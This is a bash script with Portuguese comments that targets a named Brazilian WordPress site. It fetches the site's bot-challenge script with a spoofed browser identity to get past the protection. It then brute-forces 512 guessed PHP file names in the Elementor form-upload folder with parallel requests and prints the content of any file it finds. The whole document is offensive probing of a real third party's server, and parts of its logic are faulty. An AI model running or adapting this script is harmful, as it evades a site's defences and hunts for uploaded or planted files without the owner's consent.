#!/usr/bin/env bash
# probe9 - confirma o desbloqueio: GET ext.js -> calib (index=200, dead=404) -> mini-sweep 512 draws.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT=/tmp/rvgp9; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/probe9.log"; }
log "=== PROBE9 START ==="
log "--- step 1: unlock (GET ext.js c/ Referer) ---"
curl -s -D "$OUT/uh.txt" -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js"
log "ext.js=$(wc -c < "$OUT/ext.js")B headers:"
tr -d '\r' < "$OUT/uh.txt" | grep -iE 'HTTP/|set-cookie|cache-control|expires|age' | head -8 | tee -a "$OUT/probe9.log"
log "--- step 2: calib ---"
pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}index.php/")
pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}deadbeef0.php/")
log "calib: existe=$pi (esperado 200) ausente=$pd (esperado 404)"
if [[ "$pi" != "200" ]]; then log "CALIB FALHOU - unlock nao funcionou"; fi
log "--- step 3: mini-sweep 512 draws (6b181bf0) ---"
PFX="6b181bf0"; N=512
: > "$OUT/urls.txt"
for ((i=0;i<N;i++)); do printf '%s\n' "${FORMS}${PFX}$(printf '%05x' $i).php/" >> "$OUT/urls.txt"; done
: > "$OUT/cfg.txt"
lo=0; hi=$((N/16)); b=0
while (( lo < N )); do
  hi=$((lo+16)); (( hi > N )) && hi=$N
  : > "$OUT/k.cfg"
  for ((k=lo;k<hi;k++)); do printf 'url = "%s"\n' "$(sed -n "$((k+1))p" "$OUT/urls.txt")" >> "$OUT/k.cfg"; done
  res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  lo=$hi; b=$((b+1))
done
# refaz com contagem de codigos (o de cima so imprime) - segunda passada correta:
c200=0; c404=0; r403=0; r000=0; drawn=0
lo=0
while (( lo < N )); do
  hi=$((lo+16)); (( hi > N )) && hi=$N
  : > "$OUT/k.cfg"
  for ((k=lo;k<hi;k++)); do printf 'url = "%s"\n' "$(sed -n "$((k+1))p" "$OUT/urls.txt")" >> "$OUT/k.cfg"; done
  res=$(curl -s -Z --parallel-max 16 -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 -A "$UA" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"
    case "$code" in
      200) c200=$((c200+1));;
      404) c404=$((c404+1));;
      403) r403=$((r403+1));;
      000) r000=$((r000+1));;
    esac
  done <<< "$res"
  lo=$hi
done
log "mini-sweep: drawn=$drawn 200=$c200 404=$c404 r403=$r403 r000=$r000"
log "--- step 4: corpo de um 200 (se houver) ---"
if (( c200 > 0 )); then
  u=$(grep -oE 'https://[^ ]+\.php/' "$OUT/urls.txt" | head -1)
  : > "$OUT/k2.cfg"; printf 'url = "%s"\n' "$u" >> "$OUT/k2.cfg"
  curl -s -Z -K "$OUT/k2.cfg" --max-time 20 -A "$UA" | head -c 300 | tr '\n' ' ' | tee -a "$OUT/probe9.log"
  echo
fi
log "=== PROBE9 END ==="